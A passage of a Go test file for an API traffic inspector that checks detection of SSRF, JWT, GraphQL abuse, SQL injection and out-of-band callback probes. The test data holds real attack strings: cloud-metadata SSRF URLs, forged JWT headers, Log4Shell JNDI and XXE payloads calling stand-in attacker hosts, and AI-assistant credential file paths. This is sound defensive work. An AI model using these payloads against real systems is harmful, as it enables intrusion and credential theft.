	if detail, bad := InspectJWTString("Bearer "+tenKBJWT, "api.acme.example"); !bad || !strings.Contains(detail, "alg:none") {
		t.Fatalf("A3-P2-1: missed 10 KiB padded JWT header alg:none: bad=%v detail=%q (hdrB64Len=%d)", bad, detail, len(tenKBJWT))
	}
}

func TestRound1GraphQLDepthDirectiveFragmentAmplificationZeroAlloc(t *testing.T) {
	rGQL := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/graphql"},
		Header: http.Header{"Content-Type": {"application/json"}},
	}

	// 1. Nested selection depth >= 16 (including across >2 KiB \uXXXX escaped JSON chunks) -> graphql_depth_abuse (45 pts)!
	deep16 := `{"query":"` + strings.Repeat(" ", 1950) + `\u007b a1 { a2 { a3 { a4 { a5 { a6 { a7 { a8 { a9 { a10 { a11 { a12 { a13 { a14 { a15 { id } } } } } } } } } } } } } } }\u007d"}`
	if res := InspectAgentic(rGQL, "/graphql", deep16, AgenticOptions{}); !hasFinding(res, "graphql_depth_abuse") {
		t.Fatalf("missed GraphQL depth >=16 amplification: %+v", res)
	}
	// Depth 6 and Relay depth 12 normal queries -> 0 findings!
	depth6 := `{"query":"query GetOrder { viewer { account { orders { items { product { name } } } } } }"}`
	depth12 := `{"query":"query RelayConn { viewer { org { team { projects { edges { node { issues { edges { node { author { profile { id } } } } } } } } } } }"}`
	if res := InspectAgentic(rGQL, "/graphql", depth6, AgenticOptions{}); res.Count != 0 {
		t.Fatalf("false positive on depth-6 GraphQL query: %+v", res)
	}
	if res := InspectAgentic(rGQL, "/graphql", depth12, AgenticOptions{}); res.Count != 0 {
		t.Fatalf("false positive on depth-12 Relay GraphQL query: %+v", res)
	}

	// 2. Directive overloading >= 15 -> graphql_depth_abuse!
	var dirQuery strings.Builder
	dirQuery.WriteString(`{"query":"query { user `)
	for i := 0; i < 15; i++ {
		dirQuery.WriteString(`@include(if: true) `)
	}
	dirQuery.WriteString(`{ id } }"}`)
	if res := InspectAgentic(rGQL, "/graphql", dirQuery.String(), AgenticOptions{}); !hasFinding(res, "graphql_depth_abuse") {
		t.Fatalf("missed GraphQL >=15 directive overloading: %+v", res)
	}
	// @mentions inside GraphQL string literals / block strings / variables -> 0 findings!
	benignMentions := `{"query":"mutation { postComment(text: \"@a @b @c @d @e @f @g @h @i @j @k @l @m @n @o @p @q\") { id } }","variables":{"bio":"@1 @2 @3 @4 @5 @6 @7 @8 @9 @10 @11 @12 @13 @14 @15"}}`
	if res := InspectAgentic(rGQL, "/graphql", benignMentions, AgenticOptions{}); res.Count != 0 {
		t.Fatalf("false positive on @mentions inside GraphQL string literals/variables: %+v", res)
	}

	// 3. Fragment spread amplification >= 12 (...Frag, excluding ... on Type) -> graphql_depth_abuse!
	var fragSpread strings.Builder
	fragSpread.WriteString(`{"query":"query { node { `)
	for i := 1; i <= 12; i++ {
		fmt.Fprintf(&fragSpread, `...Frag%d `, i)
	}
	fragSpread.WriteString(`} }"}`)
	if res := InspectAgentic(rGQL, "/graphql", fragSpread.String(), AgenticOptions{}); !hasFinding(res, "graphql_depth_abuse") {
		t.Fatalf("missed GraphQL >=12 fragment spread amplification: %+v", res)
	}
	// 15 inline type-condition fragments (... on TypeName) -> 0 findings!
	var inlineOn strings.Builder
	inlineOn.WriteString(`{"query":"query { search { `)
	for i := 1; i <= 15; i++ {
		fmt.Fprintf(&inlineOn, `... on EntityType%d { id } `, i)
	}
	inlineOn.WriteString(`} }"}`)
	if res := InspectAgentic(rGQL, "/graphql", inlineOn.String(), AgenticOptions{}); res.Count != 0 {
		t.Fatalf("false positive on '... on Type' inline fragments: %+v", res)
	}

	// 4. Zero-alloc check on GraphQL inspection!
	if allocs := testing.AllocsPerRun(200, func() {
		_ = InspectAgentic(rGQL, "/graphql", depth6, AgenticOptions{})
		_ = InspectAgentic(rGQL, "/graphql", deep16, AgenticOptions{})
	}); allocs != 0 {
		t.Fatalf("GraphQL InspectAgentic allocated %.1f allocs/op, want 0", allocs)
	}
}

func TestRound1BlindSSRF_OracleIMDS_IMDSv2_JWTJWK_AndAgentHeaders(t *testing.T) {
	// 1. DNS-rebinding metadata hosts, Oracle Cloud IMDS (192.0.0.192), and IMDSv2 token headers.
	ssrfPayloads := []string{
		"http://169.254.169.254.nip.io/latest/meta-data/",
		"http://169-254-169-254.sslip.io/latest/meta-data/iam/",
		"http://127.0.0.1.xip.io:8080/admin",
		"http://100.100.100.200.nip.io/latest/meta-data/",
		"http://a9fea9fe.nip.io/latest/meta-data/",
		"http://192.0.0.192/opc/v2/instance/",
		"http://0xc00000c0/opc/v1/instance/",
		"http://[::ffff:192.0.0.192]/opc/v2/instance/",
	}
	for _, p := range ssrfPayloads {
		r, _ := http.NewRequest(http.MethodGet, "https://api.acme.example/v1/fetch?url="+url.QueryEscape(p), nil)
		r.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
		r.Header.Set("Accept", "application/json")
		res := InspectAgentic(r, "/v1/fetch", "", AgenticOptions{})
		if !hasFinding(res, "oast_ssrf_probe") {
			t.Errorf("InspectAgentic missed SSRF payload %q: %+v", p, res)
		}
		if fs := Inspect(r, "", nil); !strings.Contains(names(fs), "payload_ssrf") {
			t.Errorf("Inspect missed SSRF payload %q: %+v", p, fs)
		}
	}

	// AWS IMDSv2 token-mint headers (both on wire r.Header and inside body).
	for _, hdr := range []string{"X-Aws-Ec2-Metadata-Token-Ttl-Seconds", "X-Aws-Ec2-Metadata-Token"} {
		rIMDS2, _ := http.NewRequest(http.MethodPut, "https://api.acme.example/latest/api/token", nil)
		rIMDS2.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
		rIMDS2.Header.Set("Accept", "*/*")
		rIMDS2.Header.Set(hdr, "21600")
		if res := InspectAgentic(rIMDS2, "/latest/api/token", "", AgenticOptions{}); !hasFinding(res, "oast_ssrf_probe") {
			t.Errorf("InspectAgentic missed IMDSv2 header %s: %+v", hdr, res)
		}
		if fs := Inspect(rIMDS2, "", nil); !strings.Contains(names(fs), "payload_ssrf") {
			t.Errorf("Inspect missed IMDSv2 header %s: %+v", hdr, fs)
		}
	}

	// Public nip.io/sslip.io IPs and 192.0.0.19 must have 0% FPR!
	for _, safeURL := range []string{"https://203.0.113.42.nip.io/app", "https://8-8-8-8.sslip.io/", "https://192.0.0.19/status"} {
		rSafe, _ := http.NewRequest(http.MethodGet, "https://api.acme.example/v1/link?u="+url.QueryEscape(safeURL), nil)
		rSafe.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131.0")
		rSafe.Header.Set("Accept", "application/json")
		if res := InspectAgentic(rSafe, "/v1/link", "", AgenticOptions{}); res.Count != 0 {
			t.Errorf("false positive on public URL %q: %+v", safeURL, res)
		}
	}

	// 2. JWT CVE-2018-0114 embedded "jwk":{...}, escaped "\u006awk":{...}, same-host traversal jku, and kid traversal/SQLi (0 B/op)!
	mkJWT := func(hdrJSON string) string {
		return "Bearer " + base64.RawURLEncoding.EncodeToString([]byte(hdrJSON)) + "." +
			base64.RawURLEncoding.EncodeToString([]byte(`{"sub":"admin"}`)) + ".sig"
	}
	badJWTs := []string{
		mkJWT(`{"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","n":"AQAB","e":"AQAB"}}`),
		mkJWT(`{"alg":"RS256","\u006awk":{"kty":"OKP","crv":"Ed25519","x":"11qYAYKxCrfVS_7TyWQHOg7hcvPapiMlrwIaaPcHURo"}}`),
		mkJWT(`{"alg":"RS256","jku":"https://api.acme.example/api/../uploads/attacker-jwks.json"}`),
		mkJWT(`{"alg":"RS256","jku":"https://api.acme.example/redirect?url=https://evil.oast.pro/jwks.json"}`),
		mkJWT(`{"alg":"HS256","kid":"../../../../dev/null"}`),
		mkJWT(`{"alg":"HS256","kid":"key1' UNION SELECT 'secret'--"}`),
	}
	for _, tok := range badJWTs {
		if _, bad := InspectJWTString(tok, "api.acme.example"); !bad {
			t.Errorf("InspectJWTString missed malicious JWT: %s", tok)
		}
	}
	goodJWTs := []string{
		mkJWT(`{"alg":"RS256","typ":"JWT","kid":"a/b+c==","jwk":null}`),
		mkJWT(`{"alg":"RS256","jku":"https://api.acme.example/.well-known/jwks.json","kid":"k26-1a-abcdef234567"}`),
	}
	for _, tok := range goodJWTs {
		if det, bad := InspectJWTString(tok, "api.acme.example"); bad {
			t.Errorf("InspectJWTString false positive (%s) on benign JWT: %s", det, tok)
		}
	}
	jwkSample := badJWTs[0]
	if allocs := testing.AllocsPerRun(200, func() { _, _ = InspectJWTString(jwkSample, "api.acme.example") }); allocs != 0 {
		t.Fatalf("InspectJWTString embedded jwk check allocated %.1f allocs/op, want 0", allocs)
	}

	// 3. New fuzzer/agent headers & bounded scanner UAs.
	for _, hdr := range []string{"X-Schemathesis-TestCaseId", "X-Restler-Seq", "X-Autoattacker-Id", "X-Cai-Run", "X-Pyrit-Id", "X-Garak-Probe"} {
		rH := &http.Request{
			Method: http.MethodGet,
			Host:   "api.acme.example",
			URL:    &url.URL{Path: "/api/v1/users"},
			Header: http.Header{hdr: {"test-123"}},
		}
		if res := InspectAgentic(rH, "/api/v1/users", "", AgenticOptions{}); !hasFinding(res, "agent_header") {
			t.Errorf("InspectAgentic missed agent/fuzzer header %s: %+v", hdr, res)
		}
	}
	for _, ua := range []string{
		"schemathesis/3.36.2", "RESTler/9.2.0", "garak/0.9.1", "PyRIT/0.6.0",
		"AutoAttacker/1.0", "CAI-Agent/0.4", "mcp-scan/0.2.1", "browser-use/0.1.40",
		"nodriver/0.38", "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Camoufox/133.0",
	} {
		if got := Classify(ua, nil); got != "scanner" {
			t.Errorf("Classify(%q) = %q, want scanner", ua, got)
		}
	}
	for _, safeUA := range []string{"Mozilla/5.0 WrestlerApp/2.0", "Mozilla/5.0 PyriteBrowser/1.0", "Mozilla/5.0 GarakhanianPortal/3.1"} {
		if got := Classify(safeUA, nil); got != "" {
			t.Errorf("Classify(%q) false positive = %q, want empty", safeUA, got)
		}
	}
}

func TestRound2JWTQuoteParityAndGraphQLPlusFormEvasionZeroAlloc(t *testing.T) {
	mkJWT := func(hdrJSON string) string {
		return "Bearer " + base64.RawURLEncoding.EncodeToString([]byte(hdrJSON)) + "." +
			base64.RawURLEncoding.EncodeToString([]byte(`{"sub":"admin"}`)) + ".sig"
	}

	// 1. Round 2 (#13 A.1): JWT quote-parity inversion & chunk-boundary escape vectors.
	quoteParityAttacks := []struct {
		name string
		hdr  string
		want string
	}{
		{"array_colon_alg_none", `{"x":["a",": "],"alg":"none"}`, "alg:none"},
		{"array_colon_jwk_obj", `{"x":["a",": "],"jwk":{"kty":"RSA","n":"AQAB","e":"AQAB"}}`, "embedded jwk"},
		{"array_colon_kid_lfi", `{"x":["a",": "],"kid":"../../../../etc/passwd"}`, "kid"},
		{"jwk_string_then_alg_none", `{"jwk":"x","alg":"none"}`, "alg:none"},
		{"nested_obj_arr_alg_none", `{"x":{"arr":["v1",": \"esc\"","v2"]},"alg":"None"}`, "alg:none"},
		{"chunk_boundary_unicode_escape", `{"pad":"` + strings.Repeat("Z", 371) + `","\u0061lg":"\u006eone"}`, "alg:none"},
	}
	for _, tc := range quoteParityAttacks {
		tok := mkJWT(tc.hdr)
		detail, bad := InspectJWTString(tok, "api.acme.example")
		if !bad || !strings.Contains(detail, tc.want) {
			t.Fatalf("Round 2 JWT (%s) missed: bad=%v detail=%q hdr=%s", tc.name, bad, detail, tc.hdr)
		}
	}

	// Benign JWTs with RFC 7515 "crit" array & nested metadata must have 0% FPR.
	benignArrayJWTs := []string{
		mkJWT(`{"alg":"RS256","crit":["exp","nbf"],"kid":"a/b+c==","typ":"JWT"}`),
		mkJWT(`{"x":["a",": "],"alg":"RS256","kid":"k26-prod-01"}`),
	}
	for _, tok := range benignArrayJWTs {
		if detail, bad := InspectJWTString(tok, "api.acme.example"); bad {
			t.Fatalf("Round 2 benign array JWT false positive (%s): %s", detail, tok)
		}
	}

	// 2. Round 2 (#15 1.1): GraphQL '+' form-space evasion across GET query, %71uery, HPP, and POST x-www-form-urlencoded.
	var plusAliasesPct, plusAliasesRaw, plusFrags strings.Builder
	plusAliasesPct.WriteString("%7B")
	plusAliasesRaw.WriteString("{")
	plusFrags.WriteString("%7B+node+%7B")
	for i := 1; i <= 12; i++ {
		fmt.Fprintf(&plusAliasesPct, "+a%d+%%3A+order+%%28+id+%%3A+%d+%%29+%%7B+total+%%7D", i, i)
		fmt.Fprintf(&plusAliasesRaw, "+a%d+:+me", i)
		fmt.Fprintf(&plusFrags, "+...Frag%d", i)
	}
	plusAliasesPct.WriteString("+%7D")
	plusAliasesRaw.WriteString("+}")
	plusFrags.WriteString("+%7D+%7D")

	// GET /graphql?query=%7B+a1+%3A+order...
	rGetPct := &http.Request{
		Method: http.MethodGet,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/graphql", RawQuery: "query=" + plusAliasesPct.String()},
	}
	if res := InspectAgentic(rGetPct, "/graphql", "", AgenticOptions{}); !hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("missed GET /graphql '+'-encoded %%3A alias batch: %+v", res)
	}

	// GET /graphql?query={+a1+:+me+...} (no %XX, only '+' spaces)
	rGetRawPlus := &http.Request{
		Method: http.MethodGet,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/graphql", RawQuery: "query=" + plusAliasesRaw.String()},
	}
	if res := InspectAgentic(rGetRawPlus, "/graphql", "", AgenticOptions{}); !hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("missed GET /graphql raw '+'-space alias batch: %+v", res)
	}

	// GET /graphql?%71uery=%7B+node+%7B+...Frag1+... (percent-encoded 'query' key + '+' spaces)
	rGetEncKey := &http.Request{
		Method: http.MethodGet,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/graphql", RawQuery: "%71uery=" + plusFrags.String()},
	}
	if res := InspectAgentic(rGetEncKey, "/graphql", "", AgenticOptions{}); !hasFinding(res, "graphql_depth_abuse") {
		t.Fatalf("missed GET /graphql %%71uery '+' fragment spread amplification: %+v", res)
	}

	// GET /graphql HPP duplicate query param (?query=%7B+me+%7D&query=...)
	rGetHPP := &http.Request{
		Method: http.MethodGet,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/graphql", RawQuery: "query=%7B+me+%7D&query=" + plusAliasesPct.String()},
	}
	if res := InspectAgentic(rGetHPP, "/graphql", "", AgenticOptions{}); !hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("missed GET /graphql HPP duplicate query alias batch: %+v", res)
	}

	// POST /graphql Content-Type: application/x-www-form-urlencoded (>2 KiB padded '+' form body)
	rPostForm := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/graphql"},
		Header: http.Header{"Content-Type": {"application/x-www-form-urlencoded; charset=UTF-8"}},
	}
	paddedFormBody := "operationName=Batch&pad=" + strings.Repeat("x", 2100) + "&query=" + plusAliasesPct.String()
	if res := InspectAgentic(rPostForm, "/graphql", paddedFormBody, AgenticOptions{}); !hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("missed POST /graphql x-www-form-urlencoded '+' alias batch: %+v", res)
	}

	// POST /v2/rpc (custom path) with x-www-form-urlencoded introspection
	rPostFormCustom := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/v2/rpc"},
		Header: http.Header{"Content-Type": {"application/x-www-form-urlencoded"}},
	}
	if res := InspectAgentic(rPostFormCustom, "/v2/rpc", "query=%7B+%5f%5fschema+%7B+types+%7B+name+%7D+%7D+%7D", AgenticOptions{}); !hasFinding(res, "graphql_introspect") {
		t.Fatalf("missed POST /v2/rpc x-www-form-urlencoded '+' introspection: %+v", res)
	}

	// Zero-FPR: '+' inside JSON "query" strings or non-query form fields MUST stay literal '+' / score 0!
	rPostJSON := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/graphql"},
		Header: http.Header{"Content-Type": {"application/json"}},
	}
	jsonLiteralPlus := `{"query":"query { search(q: \"a1+:+b a2+:+b a3+:+b a4+:+b a5+:+b a6+:+b a7+:+b a8+:+b a9+:+b a10+:+b a11+:+b a12+:+b\") { id } }"}`
	if res := InspectAgentic(rPostJSON, "/graphql", jsonLiteralPlus, AgenticOptions{}); res.Count != 0 {
		t.Fatalf("false positive on '+' inside JSON GraphQL string literal: %+v", res)
	}
	if res := InspectAgentic(rPostForm, "/graphql", "variables="+plusAliasesPct.String()+"&query=%7B+viewer+%7B+id+%7D+%7D", AgenticOptions{}); res.Count != 0 {
		t.Fatalf("false positive on non-query form field in x-www-form-urlencoded POST: %+v", res)
	}

	// Zero-alloc verification on new JWT & form-encoded GraphQL paths!
	sampleJWT := mkJWT(`{"x":["a",": "],"alg":"none"}`)
	if allocs := testing.AllocsPerRun(200, func() {
		_, _ = InspectJWTString(sampleJWT, "api.acme.example")
		_ = InspectAgentic(rPostForm, "/graphql", paddedFormBody, AgenticOptions{})
	}); allocs != 0 {
		t.Fatalf("Round 2 JWT/GraphQL paths allocated %.1f allocs/op, want 0", allocs)
	}
}

func TestRound3OffPathGraphQLMultipartAndJWTX5CZeroAlloc(t *testing.T) {
	mkJWT := func(hdrJSON string) string {
		return "Bearer " + base64.RawURLEncoding.EncodeToString([]byte(hdrJSON)) + "." +
			base64.RawURLEncoding.EncodeToString([]byte(`{"sub":"admin"}`)) + ".sig"
	}

	// 1. Malformed/injected x5c header probes caught, while valid Base64 DER X.509 chains ("MII...", Microsoft ADFS / Apple JWS) have 0% FPR (#31 Item 1).
	for _, atkHdr := range []string{
		`{"alg":"RS256","x5c":["https://evil.oast.pro/cert.pem"]}`,
		`{"alg":"RS256","x5c":["../../../../etc/passwd"]}`,
		`{"alg":"RS256","x5c":["-----BEGIN CERTIFICATE-----\nMIIC5zCCAc+gAwIBAgIBAA=="]}`,
		`{"alg":"RS256","x5c":["MIIC' UNION SELECT 'secret'--"]}`,
		`{"x":["a",": "],"\u00785c":["${jndi:ldap://evil.oast.pro/a}"]}`,
		`{"alg":"RS256","x5c":[{"kty":"RSA"}]}`,
	} {
		if det, bad := InspectJWTString(mkJWT(atkHdr), "api.acme.example"); !bad || !strings.Contains(det, "x5c") {
			t.Fatalf("missed JWT malformed/injected x5c probe for %s: bad=%v det=%q", atkHdr, bad, det)
		}
	}
	for _, safeHdr := range []string{
		`{"alg":"RS256","x5c":["MIIC5zCCAc+gAwIBAgIBADANBgkqhkiG9w0BAQsFADASMRAwDgYDVQQDDAdhdHRhY2tlcg=="],"kid":"adfs-k1"}`,
		`{"alg":"ES256","x5c":["MIIC5zCCAc+gAwIBAgIBADANBgkqhkiG9w0BAQsFADASMRAwDgYDVQQDDAapple","MIIB1DCCAT2gAwIBAgIBATANBgkqhkiG9w0BAQsFADAUMRIwEAYDVQQDDAlBcHBsZSBSb290"]}`,
		`{"alg":"RS256","x5c":[],"kid":"k1"}`,
		`{"alg":"RS256","x5c":null,"kid":"k1"}`,
	} {
		if det, bad := InspectJWTString(mkJWT(safeHdr), "api.acme.example"); bad {
			t.Fatalf("false positive on benign ADFS/Apple JWS x5c JWT %s: %q", safeHdr, det)
		}
	}

	// 2. #22 Item 3: Off-path GraphQL endpoints (/api, /v1/query, /upload) across JSON object, variables-first JSON,
	//    GET/form query=..., 20-op JSON batch array, and multipart/form-data operations=...
	var aliasesGQL, batchOpsJSON strings.Builder
	aliasesGQL.WriteString("{ ")
	batchOpsJSON.WriteString("[")
	for i := 0; i < 20; i++ {
		if i < 13 {
			fmt.Fprintf(&aliasesGQL, "a%d : order(id:%d){id} ", i, i)
		}
		if i > 0 {
			batchOpsJSON.WriteByte(',')
		}
		fmt.Fprintf(&batchOpsJSON, `{"query":"mutation { resetPin(code: \"%04d\") }"}`, i)
	}
	aliasesGQL.WriteString("}")
	batchOpsJSON.WriteString("]")

	// (a) POST /api with shorthand "{ a0 : order ... }"
	rAPI := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/api"},
		Header: http.Header{"Content-Type": {"application/json"}},
	}
	if res := InspectAgentic(rAPI, "/api", `{"query":"`+aliasesGQL.String()+`"}`, AgenticOptions{}); !hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("#22 Item 3(a): missed off-path POST /api JSON shorthand GraphQL alias batch: %+v", res)
	}

	// (b) POST /v1/query with variables-first {"variables":{},"query":"mutation Run { ... }"}
	rV1Query := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/v1/query"},
		Header: http.Header{"Content-Type": {"application/json"}},
	}
	varsFirstBody := `{"variables":{"nested":{"k":"v"}},"query":"query BatchOrders ` + aliasesGQL.String() + `"}`
	if res := InspectAgentic(rV1Query, "/v1/query", varsFirstBody, AgenticOptions{}); !hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("#22 Item 3(b): missed off-path POST /v1/query variables-first GraphQL alias batch: %+v", res)
	}

	// (c) GET /api?query=... with '+' form spaces
	rGetAPI := &http.Request{
		Method: http.MethodGet,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/api", RawQuery: "query=" + url.QueryEscape(aliasesGQL.String())},
	}
	if res := InspectAgentic(rGetAPI, "/api", "", AgenticOptions{}); !hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("#22 Item 3(c): missed off-path GET /api?query=... GraphQL alias batch: %+v", res)
	}

	// (d) POST /api 13-op JSON batch array
	if res := InspectAgentic(rAPI, "/api", batchOpsJSON.String(), AgenticOptions{}); !hasFinding(res, "graphql_batch_abuse") {
		t.Fatalf("#22 Item 3(d): missed off-path POST /api JSON batch array: %+v", res)
	}

	// (e) POST /api multipart/form-data graphql-multipart-request-spec operations=...
	boundary := "------------------------7d9f1a2b3c4d"
	multipartBody := "--" + boundary + "\r\n" +
		`Content-Disposition: form-data; name="operations"` + "\r\n\r\n" +
		`{"query":"mutation ($file: Upload!) ` + aliasesGQL.String() + `","variables":{"file":null}}` + "\r\n" +
		"--" + boundary + "\r\n" +
		`Content-Disposition: form-data; name="map"` + "\r\n\r\n" +
		`{"0":["variables.file"]}` + "\r\n" +
		"--" + boundary + "--\r\n"
	rMulti := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/api"},
		Header: http.Header{"Content-Type": {"multipart/form-data; boundary=" + boundary}},
	}
	if res := InspectAgentic(rMulti, "/api", multipartBody, AgenticOptions{}); !hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("#22 Item 3(e): missed off-path multipart/form-data operations GraphQL alias batch: %+v", res)
	}

	// (f) Zero-FPR & 0 allocs/op on ordinary REST search endpoints using {"query":"..."} or GET /api/search?query=...
	rSearch := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/api/v1/search", RawQuery: "query=query+execution+plan+in+postgresql"},
		Header: http.Header{"Content-Type": {"application/json"}},
	}
	benignSearchBody := `{"query":"mutation of genes in biology: a1:x a2:x a3:x a4:x a5:x a6:x a7:x a8:x a9:x a10:x a11:x a12:x","limit":20}`
	if res := InspectAgentic(rSearch, "/api/v1/search", benignSearchBody, AgenticOptions{}); res.Count != 0 {
		t.Fatalf("false positive on REST /api/v1/search prose query: %+v", res)
	}
	if allocs := testing.AllocsPerRun(200, func() {
		_ = InspectAgentic(rSearch, "/api/v1/search", benignSearchBody, AgenticOptions{})
		_ = InspectAgentic(rMulti, "/api", multipartBody, AgenticOptions{})
	}); allocs != 0 {
		t.Fatalf("Round 3 off-path GraphQL / multipart InspectAgentic allocated %.1f allocs/op, want 0", allocs)
	}
}

func TestV160ProbeClassOOBCallbackAndAIBaitPaths(t *testing.T) {
	// 1. O'Reilly contraction & 2026-12 date slug exemptions -> ProbeBaseline (0 false positives!).
	shUsers := CanonicalizeRoute("/api/v1/users", "application/json")
	for _, q := range []string{
		"last_name=O%27Reilly&month=2026-12",
		"author=d'Arcy&note=don't+panic&range=10-20",
	} {
		obs := ClassifyRequestProbe(http.MethodGet, shUsers.RouteHash, "/api/v1/users", q, "", 0, false)
		if obs.Class != ProbeBaseline {
			t.Fatalf("false positive on benign query %q: got class=%s (%+v)", q, obs.Class, obs)
		}
	}

	// 2. Order-independent ShapeKey32 + CyberStrike repeatBaseline twin `^m[0-9a-f]{10}$` nonces!
	obsAB := ClassifyRequestProbe(http.MethodGet, shUsers.RouteHash, "/api/v1/users", "a=1001&b=active&cb=m0123456789", "", 0, false)
	obsBA := ClassifyRequestProbe(http.MethodGet, shUsers.RouteHash, "/api/v1/users", "b=active&a=1002-1&cb=mabcdef0123", "", 1001, true)
	if !obsAB.HasTwinNonceM10 || !obsAB.HasBaselineInt || obsAB.BaselineInt != 1001 {
		t.Fatalf("expected twin nonce + baseline int 1001, got %+v", obsAB)
	}
	if obsAB.ShapeKey32 != obsBA.ShapeKey32 {
		t.Fatalf("ShapeKey32 not order/nonce-independent: %x != %x", obsAB.ShapeKey32, obsBA.ShapeKey32)
	}
	if obsBA.Class != ProbeArithEval || !obsBA.HasArithEval || obsBA.ArithResult != 1001 {
		t.Fatalf("expected 1002-1 == 1001 -> ProbeArithEval (1001), got %+v", obsBA)
	}

	// 3. Vortex 5-digit mintTemplateCanary() int64 multiplication ({{48271*73919}} = 3568144049, > int32 max!).
	obsVortex := ClassifyRequestProbe(http.MethodPost, shUsers.RouteHash, "/api/v1/users", "", `{"name":"{{48271*73919}}"}`, 0, false)
	if obsVortex.Class != ProbeArithEval || !obsVortex.HasArithEval || obsVortex.ArithResult != 48271*73919 {
		t.Fatalf("expected Vortex 5-digit int64 canary evaluation %d, got %+v", int64(48271)*73919, obsVortex)
	}

	// 4. Quote syntax, BoolTrue, BoolFalse, TypeCoercion, TimeDelay.
	if got := ClassifyRequestProbe(http.MethodGet, shUsers.RouteHash, "/api/v1/users", "id=1001'", "", 0, false).Class; got != ProbeQuoteSyntax {
		t.Fatalf("expected ProbeQuoteSyntax, got %s", got)
	}
	if got := ClassifyRequestProbe(http.MethodGet, shUsers.RouteHash, "/api/v1/users", "id=1+OR+1=1", "", 0, false).Class; got != ProbeBoolTrue {
		t.Fatalf("expected ProbeBoolTrue, got %s", got)
	}
	if got := ClassifyRequestProbe(http.MethodGet, shUsers.RouteHash, "/api/v1/users", "id=1+AND+1=2", "", 0, false).Class; got != ProbeBoolFalse {
		t.Fatalf("expected ProbeBoolFalse, got %s", got)
	}
	if got := ClassifyRequestProbe(http.MethodPost, shUsers.RouteHash, "/api/v1/users", "", `{"role":{"$ne":"guest"}}`, 0, false).Class; got != ProbeTypeCoercion {
		t.Fatalf("expected ProbeTypeCoercion, got %s", got)
	}
	if got := ClassifyRequestProbe(http.MethodGet, shUsers.RouteHash, "/api/v1/users", "id=1;SELECT+pg_sleep(5)", "", 0, false).Class; got != ProbeTimeDelay {
		t.Fatalf("expected ProbeTimeDelay, got %s", got)
	}

	// 5. Standardized passive zero-dial `oob_callback_probe`:
	//    (a) 75 pts hard on .oob.cyberstrike.io, <24hex>+:8053, XML SYSTEM + hex entities, and ${jndi:
	hardOOBCases := []struct {
		q    string
		body string
	}{
		{"url=http://a1b2c3.oob.cyberstrike.io/p", ""},
		{"cb=http://0123456789abcdef01234567.attacker-oob.net:8053/hit", ""},
		{"", `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://a1b2c3d4e5f60718293a4b5c.evil.org/x">]><r>&xxe;</r>`},
		{"", `{"msg":"${jndi:ldap://deadbeef0123456789abcdef.evil.org/a}"}`},
		{"url=&#x68;&#x74;&#x74;&#x70;://xx.bxss.me/t", ""},
	}
	for i, tc := range hardOOBCases {
		r := &http.Request{
			Method: http.MethodPost,
			Host:   "api.acme.example",
			URL:    &url.URL{Path: "/api/v1/import", RawQuery: tc.q},
			Header: http.Header{"Content-Type": {"application/json"}},
		}
		res := InspectAgentic(r, "/api/v1/import", tc.body, AgenticOptions{})
		if res.Count == 0 || res.Findings[0].Name != "oob_callback_probe" || res.Findings[0].Points != 75 || res.OASTDomain == "" {
			t.Fatalf("hard OOB case #%d failed: got %+v", i, res)
		}
	}

	//    (b) 35 pts soft (Once=true) on <24-lowercase-hex>.<ext-domain> inside URL/SSRF sink param
	rSoft := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/api/v1/preview"},
		Header: http.Header{"Content-Type": {"application/json"}},
	}
	resSoft := InspectAgentic(rSoft, "/api/v1/preview", `{"callback_url":"https://ssrf.0123456789abcdef01234567.custom-c2.org/hook"}`, AgenticOptions{})
	if resSoft.Count == 0 || resSoft.Findings[0].Name != "oob_callback_probe" || resSoft.Findings[0].Points != 35 || !resSoft.Findings[0].Once {
		t.Fatalf("expected 35-pt Once oob_callback_probe on <24hex> URL sink, got %+v", resSoft)
	}

	//    (c) 0 pts on internal .oob.corp CMDB JSON & non-sink fields (F2-D zero-FPR!)
	for _, benignCMDB := range []string{
		`{"hostname":"switch01.oob.corp","mgmt_ip":"10.20.30.40"}`,
		`{"url":"https://0123456789abcdef01234567.oob.corp/redfish/v1"}`,
		`{"trace_note":"0123456789abcdef01234567.telemetry.org"}`,
	} {
		if res := InspectAgentic(rSoft, "/api/v1/cmdb", benignCMDB, AgenticOptions{}); res.Count != 0 {
			t.Fatalf("false positive on benign CMDB JSON %s: %+v", benignCMDB, res)
		}
	}

	// 6. AI-assistant credential bait paths (/.claude/.credentials.json, /.claude/settings.json, /.mcp.json, /.cursor/mcp.json, /.vscode/mcp.json)
	for _, p := range []string{
		"/.claude/.credentials.json",
		"/.claude/settings.json",
		"/.mcp.json",
		"/.cursor/mcp.json",
		"/.vscode/mcp.json",
	} {
		rBait := &http.Request{
